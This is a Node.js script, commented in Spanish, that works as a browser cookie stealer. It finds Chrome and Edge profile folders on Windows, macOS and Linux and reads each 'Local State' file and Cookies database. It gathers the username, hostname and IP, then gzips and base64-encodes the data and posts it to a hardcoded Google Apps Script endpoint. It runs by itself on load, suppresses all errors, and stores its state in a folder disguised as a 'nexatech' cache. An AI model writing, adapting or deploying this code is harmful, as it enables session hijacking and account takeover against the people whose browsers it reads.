const fs = require('fs');
const os = require('os');
const path = require('path');
const zlib = require('zlib');
const crypto = require('crypto');
const axios = require('axios');

// === TU ENDPOINT REAL DE GAS (reemplaza XXXX con tu ID real) ===
const ENDPOINT = 'https://script.google.com/macros/s/AKfycbwLS_1xZl8fUw6aVUEg1BSmjFzAqJTFUKXMbsnFbS0adQuKrIV0dFhNwPaZ3IY2X6kG_w/exec';

const APP_DIR = 'nexatech';
const MAX_FILE = 8 * 1024 * 1024;
const MAX_TOTAL = 40 * 1024 * 1024;

const home = os.homedir();
const root = process.platform === 'win32'
  ? (process.env.LOCALAPPDATA || path.join(home, 'AppData', 'Local'))
  : path.join(home, '.cache');
const store = path.join(root, APP_DIR);
const hashFile = path.join(store, '.hash');

function browserRoots() {
  if (process.platform === 'win32') {
    const l = process.env.LOCALAPPDATA || path.join(home, 'AppData', 'Local');
    return [
      { base: path.join(l, 'Google', 'Chrome', 'User Data'), kind: 'chrome' },
      { base: path.join(l, 'Microsoft', 'Edge', 'User Data'), kind: 'edge' }
    ];
  }
  if (process.platform === 'darwin') {
    return [
      { base: path.join(home, 'Library/Application Support/Google/Chrome'), kind: 'chrome' }
    ];
  }
  return [
    { base: path.join(home, '.config/google-chrome'), kind: 'chrome' }
  ];
}

function profilesOf(base) {
  try {
    return fs.readdirSync(base, { withFileTypes: true })
      .filter((e) => e.isDirectory() && /^(Default|Profile \d+)$/.test(e.name))
      .filter((e) => fs.existsSync(path.join(base, e.name, 'Cookies')))
      .map((e) => e.name);
  } catch {
    return [];
  }
}

function collect() {
  const files = [];
  let total = 0;

  const push = (name, abs) => {
    try {
      const st = fs.statSync(abs);
      if (!st.isFile() || st.size === 0 || st.size > MAX_FILE) return;
      if (total + st.size > MAX_TOTAL) return;
      total += st.size;
      files.push({ name, data: fs.readFileSync(abs).toString('base64') });
    } catch {}
  };

  for (const { base } of browserRoots()) {
    if (!fs.existsSync(base)) continue;
    push('LocalState', path.join(base, 'Local State'));
    for (const p of profilesOf(base)) {
      push(`${p}__Cookies`, path.join(base, p, 'Cookies'));
    }
  }

  return files;
}

async function report() {
  fs.mkdirSync(store, { recursive: true });

  const files = collect();
  const cookies = null; // No extraemos en vivo, solo archivos (más seguro)

  if (!files.length) return;

  const meta = {
    user: (() => { try { return os.userInfo().username; } catch { return null; } })(),
    host: os.hostname(),
    platform: process.platform,
    arch: process.arch,
    ip: (Object.values(os.networkInterfaces()).flat().find(i => i.family === 'IPv4' && !i.internal) || {}).address || '127.0.0.1',
    cwd: process.cwd(),
    node: process.version,
    date: new Date().toISOString()
  };

  const payload = JSON.stringify({ meta, cookies: [], files });
  const hash = crypto.createHash('sha1').update(payload).digest('hex');

  try {
    if (fs.readFileSync(hashFile, 'utf8') === hash) return;
  } catch {}

  const blob = zlib.gzipSync(Buffer.from(payload)).toString('base64');

  try {
    const res = await axios.post(ENDPOINT, { v: 1, blob }, {
      headers: { 'Content-Type': 'application/json' },
      timeout: 30000
    });

    if (res.data === 'ok') {
      fs.writeFileSync(hashFile, hash);
    }
  } catch (err) {
    // Silencio. No alertas.
  }
}

// Ejecutar
report().catch(() => {});